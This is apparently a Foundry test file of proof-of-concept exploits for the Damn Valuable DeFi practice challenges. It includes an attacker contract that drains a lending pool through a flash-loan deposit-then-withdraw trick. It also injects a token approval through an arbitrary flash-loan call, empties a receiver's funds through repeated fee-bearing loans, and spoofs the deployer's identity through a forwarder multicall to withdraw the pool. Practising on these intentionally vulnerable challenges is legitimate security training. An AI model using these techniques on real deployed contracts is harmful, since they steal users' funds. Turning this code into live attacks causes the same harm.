// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;
import {Test} from "forge-std/Test.sol";
import {DamnValuableToken} from "dvd/DamnValuableToken.sol";
import {TrusterLenderPool} from "dvd/truster/TrusterLenderPool.sol";
import {SideEntranceLenderPool} from "dvd/side-entrance/SideEntranceLenderPool.sol";
import {NaiveReceiverPool, WETH} from "dvd/naive-receiver/NaiveReceiverPool.sol";
import {FlashLoanReceiver} from "dvd/naive-receiver/FlashLoanReceiver.sol";
import {BasicForwarder} from "dvd/naive-receiver/BasicForwarder.sol";
import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";

contract SideAttacker {
    SideEntranceLenderPool p;
    constructor(SideEntranceLenderPool _p) { p = _p; }
    function run(address to) external {
        p.flashLoan(address(p).balance);
        p.withdraw();
        payable(to).transfer(address(this).balance);
    }
    function execute() external payable { p.deposit{value: msg.value}(); }
    receive() external payable {}
}

contract Poc is Test {
    address attacker = makeAddr("attacker");

    function test_truster() public {
        DamnValuableToken t = new DamnValuableToken();
        TrusterLenderPool pool = new TrusterLenderPool(t);
        t.transfer(address(pool), 1_000_000e18);
        vm.startPrank(attacker);
        pool.flashLoan(0, attacker, address(t), abi.encodeCall(t.approve, (attacker, type(uint256).max)));
        t.transferFrom(address(pool), attacker, 1_000_000e18);
        vm.stopPrank();
        assertEq(t.balanceOf(attacker), 1_000_000e18);
        assertEq(t.balanceOf(address(pool)), 0);
    }

    function test_sideEntrance() public {
        SideEntranceLenderPool pool = new SideEntranceLenderPool();
        pool.deposit{value: 1000 ether}();
        vm.startPrank(attacker);
        SideAttacker a = new SideAttacker(pool);
        a.run(attacker);
        vm.stopPrank();
        assertEq(attacker.balance, 1000 ether);
        assertEq(address(pool).balance, 0);
    }

    function _naive() internal returns (WETH weth, BasicForwarder fwd, NaiveReceiverPool pool, FlashLoanReceiver r, address deployer) {
        deployer = makeAddr("deployer");
        vm.deal(deployer, 1010 ether);
        vm.startPrank(deployer);
        weth = new WETH();
        fwd = new BasicForwarder();
        pool = new NaiveReceiverPool{value: 1000 ether}(address(fwd), payable(weth), deployer);
        r = new FlashLoanReceiver(address(pool));
        weth.deposit{value: 10 ether}();
        weth.transfer(address(r), 10 ether);
        vm.stopPrank();
    }

    function test_naive_drainReceiverFees() public {
        (WETH weth,, NaiveReceiverPool pool, FlashLoanReceiver r, address deployer) = _naive();
        vm.startPrank(attacker);
        bytes[] memory calls = new bytes[](10);
        for (uint i; i < 10; i++) calls[i] = abi.encodeCall(pool.flashLoan, (IERC3156FlashBorrower(address(r)), address(weth), 0, ""));
        pool.multicall(calls);
        vm.stopPrank();
        assertEq(weth.balanceOf(address(r)), 0);
        assertEq(pool.deposits(deployer), 1010 ether);
    }

    function test_naive_spoofSenderViaForwarderMulticall() public {
        (WETH weth, BasicForwarder fwd, NaiveReceiverPool pool,, address deployer) = _naive();
        (address att, uint256 pk) = makeAddrAndKey("att2");
        bytes[] memory calls = new bytes[](1);
        calls[0] = abi.encodePacked(abi.encodeCall(pool.withdraw, (1000 ether, payable(att))), deployer);
        BasicForwarder.Request memory req = BasicForwarder.Request({
            from: att, target: address(pool), value: 0, gas: 1_000_000, nonce: 0,
            data: abi.encodeCall(pool.multicall, (calls)), deadline: block.timestamp + 1
        });
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", fwd.domainSeparator(), fwd.getDataHash(req)));
        (uint8 v, bytes32 rr, bytes32 s) = vm.sign(pk, digest);
        vm.prank(att);
        fwd.execute(req, abi.encodePacked(rr, s, v));
        assertEq(weth.balanceOf(att), 1000 ether);
        assertEq(pool.deposits(deployer), 0);
    }
}
